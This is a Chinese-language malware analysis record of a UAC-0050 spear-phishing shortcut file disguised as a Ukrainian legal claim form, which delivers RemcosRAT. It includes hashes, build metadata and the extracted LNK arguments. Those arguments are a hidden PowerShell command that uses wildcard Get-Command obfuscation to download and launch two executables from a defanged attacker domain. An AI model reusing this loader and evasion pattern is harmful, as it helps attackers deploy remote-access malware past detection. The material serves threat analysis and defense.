# [sample] APT 2024-04 UAC-0050 乌克兰法律索赔函双扩展名 LNK Форма претензії.chm.lnk（双载荷拉取 RemcosRAT 实样）

* **攻击类型**：APT 鱼叉邮件投递 · 司法文书主题伪装 + 双扩展名 Windows 快捷方式（`.chm.lnk`）通配符混淆 PowerShell 下载器
* **活跃时间与地区**：2024-04-05 首次捕获 · 乌克兰（重点针对政府机构、法院与国防承包商终端） · 单包实样大小 `22,528` 字节
* **涉事软件与样本**：
  * 原始样本文件名：`Форма претензії.chm.lnk`（乌克兰语意为「索赔申诉表」，`22,528` 字节）
  * 威胁组织 / 恶意家族：`UAC-0050` / `UAC0050-UkrainianClaim-LNK`（部署远控木马 `RemcosRAT`）
  * 载荷分发域名与路径（已作去活处理）：`hxxp://i-like-hokku[.]co[.]ua/securitycheck[.]exe`、`hxxp://i-like-hokku[.]co[.]ua/sud/dvs[.]exe`（`sud` 对应法院，`dvs` 对应乌克兰国家司法执行局 `ДВС` 缩写）
  * 样本构建环境元数据痕迹：主机名 `win-l34vbo71son`、SID `S-1-5-21-1416016807-307701991-2505180900-1000`
  * 样本 SHA-256：`2e7aa640b2da6d9350afba1b8ad0b65bc85ac335dde42f08cd540da8580e2a78`
  * 本地样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/UAC0050-UkrainianClaim-LNK_2e7aa640b2da_2e7aa640b2da6d9350afba1b8ad0b65bc85ac335dde42f08cd540da8580e2a78.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/UAC0050-UkrainianClaim-LNK_2e7aa640b2da6d93.lnk`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：司法索赔主题鱼叉投递与双扩展名伪装

* **行为序列与强迫交互**：
  1. 乌克兰 CERT-UA 重点追踪的威胁组织 `UAC-0050` 以法院或税务索赔申诉通知为由，向乌克兰政府部门、司法机关及国防承包商工作人员发送鱼叉邮件。
  2. 附件采用乌克兰语文件名与双扩展名策略命名：`Форма претензії.chm.lnk`（意为「索赔申诉表」）。在 Windows 默认隐藏已知文件扩展名（`.lnk`）的桌面视图下，文件外观呈现为 `.chm` 帮助文档，降低收件人的安全戒心。
* **真实诱骗原话 / 界面文案**：

> **【乌克兰语附件文件名诱饵】**
> * `Форма претензії.chm.lnk`（中文直译：「索赔申诉表.chm.lnk」）

#### 阶段 2：双击快捷方式触发隐藏 PowerShell 命令行

* **行为序列与强迫交互**：
  1. 受害者双击该快捷方式文件后，Windows Explorer 解析 LNK 结构中的目标路径 `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`。
  2. 快捷方式将工作目录设定为 `%appdata%`，并传入 `-WindowStyle hidden` 参数隐藏命令行窗口界面，使终端用户在桌面无明显异常感知的情况下执行下载指令。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段额外界面弹窗文案。

#### 阶段 3：通配符混淆命令双载荷拉取与落地执行

* **行为序列与强迫交互**：
  1. 隐藏的 PowerShell 进程执行内嵌命令行参数，其中刻意利用 `Get-Command` 配合星号通配符（`in***********e-webr*`、`in**********************e-webre*`）动态解析 `Invoke-WebRequest` Cmdlet，绕过基于明文命令关键字的静态命令行拦截规则。
  2. 进程随后从被控乌克兰本土域名 `i-like-hokku[.]co[.]ua` 连续拉取两枚仿冒安全校验与司法执行机构的 PE 可执行文件：第一枚保存为 `%appdata%\securitycheck.exe` 并立即启动，第二枚从 `/sud/dvs.exe` 下载保存为 `%appdata%\dvs.exe` 并启动执行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体界面文案。

#### 阶段 4：RemcosRAT 植入与政企机密窃密

* **行为序列与强迫交互**：
  1. 落地于 `%appdata%` 目录的 `securitycheck.exe` 与 `dvs.exe` 完成 `RemcosRAT` 远控木马加载与持久化驻留。
  2. 攻击者借此长期控制乌克兰政企与防务承包商终端，窃取涉密文档及网银/业务系统凭据。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体界面文案。

---

### 真实样本静态逆向与代码对抗特征

1. **LNK 二进制结构与构建指纹**：
   * 样本大小 `22,528` 字节，文件头十六进制魔数为 `4c000000 01140200 00000000 c0000000`（标准 Windows Shell Link 格式头）。
   * LNK TrackerDataBlock 中保留生成主机的 NetBIOS 名称 `win-l34vbo71son` 与 SID `S-1-5-21-1416016807-307701991-2505180900-1000`，图标资源指向 `SHELL32.dll`。
2. **UTF-16LE 命令行与通配符命令解析对抗**：
   * 命令行参数以 UTF-16LE 宽字符编码嵌入 LNK 的 `COMMAND_LINE_ARGUMENTS` 结构中（因此仅扫描单字节 ASCII 字符串的工具往往无法提取出外链 URL）。实际提取出的完整参数与工作目录如下：
```text
Target Path : C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
Working Dir : %appdata%
Arguments   : -WindowStyle hidden echo 21; &(Get-Command in***********e-webr*) -uri hxxp://i-like-hokku[.]co[.]ua/securitycheck[.]exe -OutFile securitycheck.exe; start securitycheck.exe ; &(Get-Command in**********************e-webre*) -uri hxxp://i-like-hokku[.]co[.]ua/sud/dvs[.]exe -OutFile dvs.exe; start dvs.exe
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无新增独立外部网页全文（本档案基于既有样本分析归档及本地实样静态逆向核验整理）
* **真实下载样本**：
  * MalwareBazaar 样本记录：[2e7aa640b2da6d9350afba1b8ad0b65bc85ac335dde42f08cd540da8580e2a78](https://bazaar.abuse.ch/sample/2e7aa640b2da6d9350afba1b8ad0b65bc85ac335dde42f08cd540da8580e2a78/)
  * 完整 SHA-256：`2e7aa640b2da6d9350afba1b8ad0b65bc85ac335dde42f08cd540da8580e2a78`
  * 本地样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/UAC0050-UkrainianClaim-LNK_2e7aa640b2da_2e7aa640b2da6d9350afba1b8ad0b65bc85ac335dde42f08cd540da8580e2a78.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/UAC0050-UkrainianClaim-LNK_2e7aa640b2da6d93.lnk`
